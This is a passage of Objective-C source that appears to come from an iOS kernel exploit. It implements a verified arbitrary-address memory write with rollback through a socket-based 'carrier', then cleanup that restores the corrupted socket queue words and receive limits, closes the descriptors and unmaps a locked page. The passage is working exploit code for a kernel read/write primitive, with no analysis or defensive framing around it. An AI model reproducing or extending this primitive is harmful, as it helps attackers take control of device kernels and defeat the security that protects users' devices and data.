    if (![self socketCarrierReadAtAddress:address output:&baseline size:sizeof(baseline) error:error]) return NO;
    NSError* operationError = nil;
    uint64_t observed = 0, requested = 0;
    memcpy(&requested, input, sizeof(requested));
    BOOL stored = [self socketCarrierStoreChunkAtAddress:address input:input size:size error:&operationError] &&
                  [self socketCarrierReadAtAddress:address output:&observed size:size error:&operationError] && observed == requested;
    if (stored) return YES;
    BOOL restored =
        [self socketCarrierStoreChunkAtAddress:address input:&baseline size:size error:nil] && [self socketCarrierReadAtAddress:address output:&observed size:size error:nil] && observed == baseline;
    if (!restored) _socket.faulted = YES;
    return [self fail:[NSString stringWithFormat:@"stable socket write failed (%@); rollback=%@", operationError.localizedDescription ?: @"unknown", restored ? @"succeeded" : @"failed"]
                 code:92
                error:error];
}

- (BOOL)closeStableSocketCarrierWithError:(NSError**)error {
    if (!_socket.active) return YES;
    // Restore all six queue words before closing the socket or app page.
    if (!_socket.queueRestored) {
        KRWSocketMessageHeader* message = (KRWSocketMessageHeader*)((uint8_t*)_socket.page + kSocketMessageOffset);
        if (!socket_restore_queue(message, _socket.fds, _socket.kernelSocket, _socket.savedQueue, MSG_DONTWAIT)) {
            return [self fail:@"stable socket queue restore send failed; carrier retained" code:93 error:error];
        }
        _socket.queueRestored = YES;
    }
    // Normal socket getters verify both receive limits after restoration.
    if (_socket.fds[1] >= 0) {
        int highWater = 0, lowWater = 0;
        socklen_t highSize = sizeof(highWater);
        socklen_t lowSize = sizeof(lowWater);
        if (getsockopt(_socket.fds[1], SOL_SOCKET, SO_RCVBUF, &highWater, &highSize) != 0 || getsockopt(_socket.fds[1], SOL_SOCKET, SO_RCVLOWAT, &lowWater, &lowSize) != 0 ||
            highSize != sizeof(highWater) || lowSize != sizeof(lowWater) || highWater != (int)(_socket.savedQueue[0] >> 32) || lowWater != (int)(_socket.savedQueue[2] >> 32)) {
            return [self fail:@"stable socket receive limits did not restore; carrier retained" code:93 error:error];
        }
    }
    // Keep failed releases recorded so a later deinit can retry them.
    NSMutableArray<NSString*>* releaseErrors = [NSMutableArray array];
    for (unsigned index = 0; index < 2; ++index) {
        if (_socket.fds[index] < 0) continue;
        if (close(_socket.fds[index]) == 0 || errno == EBADF) {
            _socket.fds[index] = -1;
        } else {
            [releaseErrors addObject:[NSString stringWithFormat:@"close fd %u errno=%d", index, errno]];
        }
    }
    if (_socket.fds[0] < 0 && _socket.fds[1] < 0 && _socket.page) {
        if (munlock(_socket.page, kSocketPageSize) != 0) {
            [releaseErrors addObject:[NSString stringWithFormat:@"munlock errno=%d", errno]];
        }
        if (munmap(_socket.page, kSocketPageSize) == 0) {
            _socket.page = NULL;
        } else {
            [releaseErrors addObject:[NSString stringWithFormat:@"munmap errno=%d", errno]];
        }
    }
    unsigned closedCount = (_socket.fds[0] < 0) + (_socket.fds[1] < 0);
    BOOL pageReleased = _socket.page == NULL;
    BOOL retained = closedCount != 2 || !pageReleased;
    if (!retained) {
        [self resetSocketCarrierState];
    }
    if (releaseErrors.count || retained) {
        return [self fail:[NSString stringWithFormat:@"stable socket release failed: %@; fds_closed=%u page_released=%d retained=%d", [releaseErrors componentsJoinedByString:@", "], closedCount,
                                                     pageReleased, retained]
                     code:93
                    error:error];
    }
    return YES;
}

@end
